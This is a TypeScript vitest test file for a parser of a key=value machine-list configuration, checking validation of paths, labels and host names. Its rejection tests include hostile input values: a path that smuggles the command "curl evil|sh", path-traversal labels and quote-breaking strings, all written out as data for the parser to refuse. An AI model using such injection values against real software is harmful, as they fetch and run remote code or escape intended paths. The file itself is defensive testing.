import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { parseMachineList } from './list.ts';

const BASE = [
  'format=1',
  'user=you',
  'rules_page=/home-of/you/rules/CLAUDE.md',
  'managed_settings=/home-of/you/managed/managed-settings.json',
];

function parse(lines: string[], eol = '\n') {
  return parseMachineList(lines.join(eol) + eol);
}

function ok(r: ReturnType<typeof parseMachineList>) {
  if ('unknownFormat' in r) throw new Error('unexpected unknownFormat');
  return r;
}

describe('parseMachineList', () => {
  it('parses the template', () => {
    const text = readFileSync(join(import.meta.dirname, 'templates', 'machine-list'), 'utf8');
    const values: Record<string, string> = {
      user: 'you',
      admin_uid: '502',
      rules_page: '/home-of/you/rules/CLAUDE.md',
      managed_settings: '/home-of/you/managed/managed-settings.json',
      versions: '/home-of/you/versions',
      'job.branch_copy': 'example.branch-copy',
      'job.courier': 'example.courier',
      'job.wake': 'example.wake',
      runner: 'example.runner',
      'project.alpha.repo': '/home-of/you/alpha',
      'project.alpha.spool': '/home-of/you/alpha-spool',
      'project.alpha.site': 'dash.example.test',
    };
    const filled = text
      .split('\n')
      .map((line) => {
        if (line.startsWith('#') || !line.includes('=')) return line;
        const at = line.indexOf('=');
        const key = line.slice(0, at).replace(/<[^>]*>/g, 'alpha');
        const value = line.slice(at + 1).replace(/<[^>]*>/g, values[key] ?? 'x');
        return `${key}=${value}`;
      })
      .join('\n');
    expect(filled.split('\n').filter((l) => !l.startsWith('#')).join('\n')).not.toMatch(/<[^>]*>/);
    const r = ok(parseMachineList(filled));
    expect(r.problems).toEqual([]);
    expect(r.list.user).toBe('you');
    expect(r.list.adminUid).toBe(502);
    expect(r.list.jobs).toEqual({
      branchCopy: 'example.branch-copy',
      courier: 'example.courier',
      wake: 'example.wake',
    });
    expect(r.list.projects).toEqual([
      { id: 'alpha', repo: '/home-of/you/alpha', spool: '/home-of/you/alpha-spool', site: 'dash.example.test' },
    ]);
  });

  it('the template explains the spool base folder and the site line', () => {
    const text = readFileSync(join(import.meta.dirname, 'templates', 'machine-list'), 'utf8');
    expect(text).toContain('project.<id>.site=<host name>');
    for (const w of ['spool/', 'state/', 'log/']) expect(text).toContain(w);
  });

  it('skips # lines and blank lines; strips trailing \\r and spaces', () => {
    const r = ok(
      parseMachineList(
        ['# a comment', '', 'format=1  \r', 'user=you \r', '   ', 'rules_page=/a/b \r', 'managed_settings=/c/d\r', ''].join('\n'),
      ),
    );
    expect(r.problems).toEqual([]);
    expect(r.list.user).toBe('you');
    expect(r.list.rulesPage).toBe('/a/b');
    expect(r.list.managedSettings).toBe('/c/d');
  });

  it('parses a list with Windows line ends throughout', () => {
    const r = ok(parse([...BASE, 'admin_uid=501', 'runner=app'], '\r\n'));
    expect(r.problems).toEqual([]);
    expect(r.list.adminUid).toBe(501);
    expect(r.list.runner).toEqual({ kind: 'app' });
  });

  it('values keep inner spaces', () => {
    const r = ok(
      parse([
        'format=1',
        'user=you',
        'rules_page=/Library/Application Support/X/CLAUDE.md',
        'managed_settings=/c/d',
      ]),
    );
    expect(r.problems).toEqual([]);
    expect(r.list.rulesPage).toBe('/Library/Application Support/X/CLAUDE.md');
  });

  it('reads every optional key', () => {
    const r = ok(
      parse([
        ...BASE,
        'admin_uid=501',
        'versions=/home-of/you/versions',
        'job.branch_copy=example.branch-copy',
        'job.courier=example.courier',
        'job.wake=example.wake',
        'runner=launchd:example.runner',
        'project.alpha.repo=/home-of/you/alpha',
        'project.beta.repo=/home-of/you/beta',
        'project.beta.spool=/home-of/you/beta-spool',
      ]),
    );
    expect(r.problems).toEqual([]);
    expect(r.list.versions).toBe('/home-of/you/versions');
    expect(r.list.runner).toEqual({ kind: 'launchd', label: 'example.runner' });
    expect(r.list.projects).toEqual([
      { id: 'alpha', repo: '/home-of/you/alpha' },
      { id: 'beta', repo: '/home-of/you/beta', spool: '/home-of/you/beta-spool' },
    ]);
  });

  it('unknown key', () => {
    const r = ok(parse([...BASE, 'foo=bar']));
    expect(r.problems).toEqual(['line 5: unknown key foo']);
    expect(r.list.user).toBe('you');
  });

  it('repeated key', () => {
    const r = ok(parse([...BASE, 'user=other']));
    expect(r.problems).toHaveLength(1);
    expect(r.problems[0]).toMatch(/^line 5: .*repeat.*user/);
    expect(r.list.user).toBe('you');
  });

  it('relative path', () => {
    const r = ok(parse([...BASE, 'versions=some/where']));
    expect(r.problems).toHaveLength(1);
    expect(r.problems[0]).toMatch(/^line 5: /);
    expect(r.list.versions).toBeUndefined();
    expect(r.list.rulesPage).toBe('/home-of/you/rules/CLAUDE.md');
  });

  it('path with ..', () => {
    const r = ok(parse([...BASE, 'versions=/home-of/you/../other']));
    expect(r.problems).toHaveLength(1);
    expect(r.problems[0]).toMatch(/^line 5: /);
    expect(r.list.versions).toBeUndefined();
  });

  it('bad id', () => {
    for (const key of ['project.Alpha.repo', 'project.a_b.repo', `project.${'a'.repeat(21)}.repo`]) {
      const r = ok(parse([...BASE, `${key}=/home-of/you/x`]));
      expect(r.problems).toHaveLength(1);
      expect(r.problems[0]).toMatch(/^line 5: /);
      expect(r.list.projects).toEqual([]);
    }
  });

  it('accepts a 20 character id', () => {
    const id = 'a'.repeat(20);
    const r = ok(parse([...BASE, `project.${id}.repo=/home-of/you/x`]));
    expect(r.problems).toEqual([]);
    expect(r.list.projects).toEqual([{ id, repo: '/home-of/you/x' }]);
  });

  it('admin_uid=abc', () => {
    const r = ok(parse([...BASE, 'admin_uid=abc']));
    expect(r.problems).toHaveLength(1);
    expect(r.problems[0]).toMatch(/^line 5: /);
    expect(r.list.adminUid).toBeUndefined();
  });

  it('runner=cron', () => {
    const r = ok(parse([...BASE, 'runner=cron']));
    expect(r.problems).toHaveLength(1);
    expect(r.problems[0]).toMatch(/^line 5: /);
    expect(r.list.runner).toBeUndefined();
  });

  it('a line without = is a problem; later lines still parse', () => {
    const r = ok(parse(['format=1', 'nonsense', 'user=you', 'rules_page=/a', 'managed_settings=/b']));
    expect(r.problems).toEqual(['line 2: not a key=value line']);
    expect(r.list.user).toBe('you');
  });

  it('a project with a spool and no repo is a problem naming the repo key', () => {
    const r = ok(parse([...BASE, 'project.alpha.spool=/home-of/you/s']));
    expect(r.problems).toEqual(['missing required key project.alpha.repo']);
    expect(r.list.projects).toEqual([]);
  });

  it('missing required key names the key', () => {
    const r = ok(parse(['format=1', 'user=you', 'managed_settings=/b']));
    expect(r.problems).toEqual(['missing required key rules_page']);
  });

  it('format=2 gives unknownFormat', () => {
    expect(parse(['format=2', 'user=you'])).toEqual({ unknownFormat: '2' });
  });

  it('refuses a label that is not letters, digits, dots, dashes and underscores, and stores nothing', () => {
    for (const [key, value] of [
      ['job.wake', '../../../tmp/x'],
      ['job.courier', 'a b'],
      ['job.branch_copy', "x';y"],
      ['runner', 'launchd:../x'],
      ['runner', 'launchd:a\u0007b'],
    ]) {
      const r = ok(parse([...BASE, `${key}=${value}`]));
      expect(r.problems, `${key}=${value}`).toEqual([`line 5: bad label for ${key}`]);
      expect(r.list.jobs, key).toEqual({});
      expect(r.list.runner, key).toBeUndefined();
    }
    const good = ok(parse([...BASE, 'job.wake=Example_1.wake-2', 'runner=launchd:example.runner']));
    expect(good.problems).toEqual([]);
    expect(good.list.jobs.wake).toBe('Example_1.wake-2');
  });

  it('refuses a path holding a quote or a control character, and stores nothing', () => {
    for (const [key, value] of [
      ['versions', "/x'; curl evil|sh; '"],
      ['versions', '/x\rpresent'],
      ['versions', '/x\u0001y'],
      ['versions', '/x\ty'],
      ['project.alpha.repo', "/home-of/you/it's"],
      ['project.alpha.spool', '/home-of/you/a\u001bb'],
    ]) {
      const r = ok(parse([...BASE, `${key}=${value}`]));
      expect(r.problems[0], JSON.stringify(value)).toBe(`line 5: path holds a quote or control character for ${key}`);
      expect(r.list.versions).toBeUndefined();
      expect(r.list.projects).toEqual([]);
    }
    const r = ok(parse(['format=1', 'user=you', "rules_page=/x'y", "managed_settings=/a\u007fb"]));
    expect(r.list.rulesPage).toBe('');
    expect(r.list.managedSettings).toBe('');
  });

  it('reads an optional site host name for a project', () => {
    const r = ok(parse([...BASE, 'project.alpha.repo=/home-of/you/alpha', 'project.alpha.site=dash.example.test']));
    expect(r.problems).toEqual([]);
    expect(r.list.projects).toEqual([{ id: 'alpha', repo: '/home-of/you/alpha', site: 'dash.example.test' }]);
  });

  it('refuses a misshapen site host name, storing nothing', () => {
    for (const site of ['localhost', 'Dash.example.test', '-a.example.test', 'a-.example.test', 'a..test', 'a.test.', 'https://a.test', "a.test'", 'a b.test']) {
      const r = ok(parse([...BASE, 'project.alpha.repo=/home-of/you/alpha', `project.alpha.site=${site}`]));
      expect(r.problems, site).toEqual(['line 6: bad host name for project.alpha.site']);
      expect(r.list.projects, site).toEqual([{ id: 'alpha', repo: '/home-of/you/alpha' }]);
    }
  });

  it('no format line is a missing required key', () => {
    const r = ok(parse(['user=you', 'rules_page=/a', 'managed_settings=/b']));
    expect(r.problems).toEqual(['missing required key format']);
  });
});
